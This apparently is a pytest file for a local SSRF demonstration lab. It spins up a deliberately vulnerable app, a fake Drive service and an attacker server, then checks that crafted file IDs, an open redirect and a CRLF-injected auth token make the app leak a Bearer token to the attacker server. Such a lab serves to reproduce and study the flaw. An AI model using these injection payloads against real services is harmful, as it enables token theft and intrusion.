import os
import sys
import time
import socket
import threading
import requests
import pytest

# ensure local module import works
sys.path.insert(0, os.path.abspath(os.path.dirname(__file__)))
import vulnerable_app, fake_drive, attacker_server


def port_is_open(port):
    s = socket.socket()
    try:
        s.connect(('127.0.0.1', port))
        s.close()
        return True
    except Exception:
        return False


def ensure_server(app, port):
    if port_is_open(port):
        return None
    t = threading.Thread(target=app.run, kwargs={'port': port, 'host': '127.0.0.1', 'use_reloader': False})
    t.daemon = True
    t.start()
    # wait for server to be ready
    timeout = 3
    start = time.time()
    while time.time() - start < timeout:
        if port_is_open(port):
            return t
        time.sleep(0.05)
    raise RuntimeError(f"Server on port {port} did not start")


@pytest.fixture(scope='module', autouse=True)
def start_demo_servers():
    # start fake_drive (5001), vulnerable_app (5000), attacker_server (7000) if not already running
    ensure_server(fake_drive.app, 5001)
    ensure_server(vulnerable_app.app, 5000)
    ensure_server(attacker_server.app, 7000)
    # allow a moment
    time.sleep(0.2)
    yield


def wait_for_attack(timeout=2.0):
    start = time.time()
    while time.time() - start < timeout:
        try:
            r = requests.get('http://127.0.0.1:7000/__requests__', timeout=0.5)
            hits = r.json()
            if hits:
                return hits
        except Exception:
            pass
        time.sleep(0.05)
    return []


def test_alt_media_triggers_ssrf():
    # clear server-side captured requests
    requests.post('http://127.0.0.1:7000/__clear__')
    resp = requests.get('http://127.0.0.1:5000/cloud/gdrive/fetch', params={'file_id': 'payload.txt?alt=media', 'access_token': 'ABC'}, timeout=3)
    assert resp.status_code == 200
    assert resp.text == 'attacker received'
    hits = wait_for_attack()
    assert len(hits) >= 1
    assert hits[0]['headers'].get('Authorization') == 'Bearer ABC'


def test_open_redirect_causes_ssrf():
    requests.post('http://127.0.0.1:7000/__clear__')
    resp = requests.get('http://127.0.0.1:5000/cloud/gdrive/fetch', params={'file_id': 'redirect_file', 'access_token': 'ABC'}, timeout=3)
    # vulnerable app follows redirect -> attacker server response returned
    assert resp.status_code == 200
    # attacker should have received a request via the open-redirect chain
    hits = wait_for_attack()
    assert len(hits) >= 1


def test_crlf_pipelining_simulation():
    requests.post('http://127.0.0.1:7000/__clear__')
    payload = {
        'fileId': '1',
        'fileName': 'test',
        # include the simulated 'SSRF:' marker in authToken to emulate header injection
        'authToken': 'x\r\nSSRF:http://127.0.0.1:7000/pwn\r\n\r\n',
        'fileType': 'slides'
    }
    resp = requests.post('http://127.0.0.1:5000/gdrive/import', json=payload, timeout=3)
    # the endpoint returns something even if it can't fully parse file metadata
    assert resp.status_code in (200, 400, 500)
    hits = wait_for_attack()
    assert len(hits) >= 1
    assert hits[0]['headers'].get('Host') in ('localhost:7000', '127.0.0.1:7000')
